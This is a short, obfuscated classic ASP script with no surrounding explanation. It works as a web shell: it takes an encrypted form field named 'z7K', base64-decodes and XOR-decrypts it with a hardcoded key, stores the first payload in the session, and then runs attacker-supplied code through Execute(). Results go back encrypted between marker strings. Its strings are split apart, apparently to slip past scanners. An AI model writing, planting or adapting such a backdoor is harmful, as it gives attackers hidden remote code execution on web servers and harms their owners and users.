<%
' b62507d68cd7
Dim rdr,wrk,frm,dst,key2
Function mark(ByVal nod)
    Dim cch,run2
    Set cch=CreateObject("Msxml"&"2.DOMDocument.3.0")
    Set run2=cch.CreateElement("base"&"64")
    run2.dataType="bin."&"base64"
    run2.text=nod
    mark=run2.nodeTypedValue
    Set run2=Nothing
    Set cch=Nothing
End Function
Function tok(opt,snk)
    Dim stm,map,hnd,box
    hnd=Len(rdr)
    Set box=CreateObject("ADO"&"DB.Stream")
    box.CharSet="iso-"&"8859-1"
    box.Type=2
    box.Open
    If IsArray(opt) Then
        stm=UBound(opt)+1
        For map=1 To stm
            box.WriteText ChrW(AscB(MidB(opt,map,1)) Xor Asc(Mid(rdr,(map Mod hnd)+1,1)))
        Next
    End If
    box.Position=0
    If snk Then
        box.Type=1
        tok=box.Read()
    Else
        tok=box.ReadText()
    End If
    Set box=Nothing
End Function
Function cfg(slt)
    cfg=slt
End Function
    rdr="6730bc"&"392a76862b"
    wrk="asp_"&"s_dcf116"
    frm="z7K"&"q"
    dst=Request.Form(frm)
    If Len(dst)>0 Then
        If IsEmpty(Session(wrk)) Then
            Session(wrk)=tok(mark(dst),False)
            Response.End
        Else
            dst=tok(mark(dst),True)
            key2=Session(wrk)
            Execute(key2)
            key2=run(dst)
            Response.Write("dc"&"f116")
            If Not IsEmpty(key2) Then
                Response.Write Base64Encode(tok(key2,True))
            End If
            Response.Write("59"&"d463")
        End If
    End If
%>